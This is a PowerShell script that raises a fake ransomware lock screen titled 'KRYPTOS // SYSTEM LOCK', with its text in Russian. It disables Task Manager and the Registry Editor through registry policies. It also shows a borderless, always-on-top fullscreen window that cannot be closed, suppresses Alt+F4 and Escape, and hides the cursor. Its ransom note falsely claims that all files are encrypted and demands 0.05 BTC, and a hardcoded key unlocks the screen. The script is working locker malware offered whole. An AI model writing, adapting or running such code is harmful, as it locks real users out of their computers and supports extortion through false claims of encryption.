# KRYPTO // SYSTEM LOCK — PowerShell fullscreen
Add-Type -AssemblyName System.Windows.Forms
Add-Type -AssemblyName System.Drawing

# --- блокировка диспетчера задач и редактора реестра ---
$pol = "HKCU:\Software\Microsoft\Windows\CurrentVersion\Policies\System"
New-Item -Path $pol -Force | Out-Null
Set-ItemProperty -Path $pol -Name DisableTaskMgr      -Value 1 -Type DWord -Force
Set-ItemProperty -Path $pol -Name DisableRegistryTools -Value 1 -Type DWord -Force

# --- форма на весь экран ---
$form = New-Object System.Windows.Forms.Form
$form.FormBorderStyle = 'None'
$form.WindowState     = 'Maximized'
$form.TopMost         = $true
$form.BackColor       = [System.Drawing.Color]::Black
$form.ShowInTaskbar   = $false
$form.KeyPreview      = $true

# --- запрет Alt+F4 и Escape ---
$form.Add_KeyDown({
    param($s,$e)
    if ($e.Alt -or $e.KeyCode -eq 'Escape' -or $e.KeyCode -eq 'F4') {
        $e.SuppressKeyPress = $true
        $e.Handled = $true
    }
})
$form.Add_FormClosing({
    param($s,$e)
    $e.Cancel = $true
})

# --- элементы ---
$fontBig   = New-Object System.Drawing.Font("Consolas", 34, [System.Drawing.FontStyle]::Bold)
$fontMid   = New-Object System.Drawing.Font("Consolas", 20, [System.Drawing.FontStyle]::Bold)
$fontSmall = New-Object System.Drawing.Font("Consolas", 14)

$title = New-Object System.Windows.Forms.Label
$title.Text      = "K R Y P T O S   //   S Y S T E M   L O C K"
$title.Font      = $fontBig
$title.ForeColor = [System.Drawing.Color]::FromArgb(220, 30, 30)
$title.AutoSize  = $true
$title.BackColor = [System.Drawing.Color]::Transparent

$body = New-Object System.Windows.Forms.Label
$body.Text      = @"
В С Е   Ф А Й Л Ы   З А Ш И Ф Р О В А Н Ы

Ключ дешифрования хранится на удалённом узле.
Перезагрузка, безопасный режим и восстановление не помогут.

Оплата:   0.05 BTC
Адрес:    bc1qxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx
Контакт:  unlock@onionmail.org

[ СИСТЕМА ОЖИДАЕТ ВВОДА КЛЮЧА ]
"@
$body.Font      = $fontMid
$body.ForeColor = [System.Drawing.Color]::FromArgb(200, 200, 200)
$body.AutoSize  = $true
$body.BackColor = [System.Drawing.Color]::Transparent
$body.TextAlign = 'MiddleCenter'

$input = New-Object System.Windows.Forms.TextBox
$input.Font        = $fontSmall
$input.Width       = 600
$input.BackColor   = [System.Drawing.Color]::Black
$input.ForeColor   = [System.Drawing.Color]::FromArgb(0, 255, 120)
$input.BorderStyle = 'FixedSingle'
$input.Text        = ""
$input.PasswordChar = ''

# --- центрирование ---
$form.Add_Resize({
    $cx = $form.ClientSize.Width / 2
    $title.Left = $cx - ($title.Width / 2)
    $title.Top  = 120
    $body.Left  = $cx - ($body.Width / 2)
    $body.Top   = $title.Bottom + 40
    $input.Left = $cx - ($input.Width / 2)
    $input.Top  = $form.ClientSize.Height - 120
})

# --- проверка ключа ---
$input.Add_KeyDown({
    param($s,$e)
    if ($e.KeyCode -eq 'Enter') {
        if ($input.Text -eq 'KRYPTO-9F3A-2024') {
            $input.ReadOnly = $true
            $body.Text = "КЛЮЧ ПРИНЯТ.`n`nДЕШИФРОВКА..."
            $body.ForeColor = [System.Drawing.Color]::FromArgb(0, 255, 120)
            $timer.Stop()
            Start-Sleep -Seconds 2
            Remove-ItemProperty -Path $pol -Name DisableTaskMgr -Force -ErrorAction SilentlyContinue
            Remove-ItemProperty -Path $pol -Name DisableRegistryTools -Force -ErrorAction SilentlyContinue
            $form.Close()
            $form.Dispose()
        } else {
            $input.Text = ""
            $body.ForeColor = [System.Drawing.Color]::FromArgb(220, 30, 30)
        }
    }
})

# --- мигающий курсор / анимация заголовка ---
$script:blink = $true
$timer = New-Object System.Windows.Forms.Timer
$timer.Interval = 500
$timer.Add_Tick({
    $script:blink = -not $script:blink
    if ($script:blink) {
        $title.ForeColor = [System.Drawing.Color]::FromArgb(220, 30, 30)
    } else {
        $title.ForeColor = [System.Drawing.Color]::FromArgb(120, 10, 10)
    }
})
$timer.Start()

# --- скрытие курсора ---
$form.Add_Shown({
    $cursorHidden = $true
    [System.Windows.Forms.Cursor]::Hide()
})

# --- блокировка системных клавиш ---
$form.Add_KeyUp({
    param($s,$e)
    if ($e.KeyCode -eq 'LWin' -or $e.KeyCode -eq 'RWin' -or
        $e.KeyCode -eq 'Tab' -and $e.Control -or
        $e.KeyCode -eq 'Escape' -and $e.Control -and $e.Shift) {
        $e.SuppressKeyPress = $true
    }
})

# --- сборка ---
$form.Controls.Add($title)
$form.Controls.Add($body)
$form.Controls.Add($input)
$input.Focus() | Out-Null
[System.Windows.Forms.Application]::Run($form)
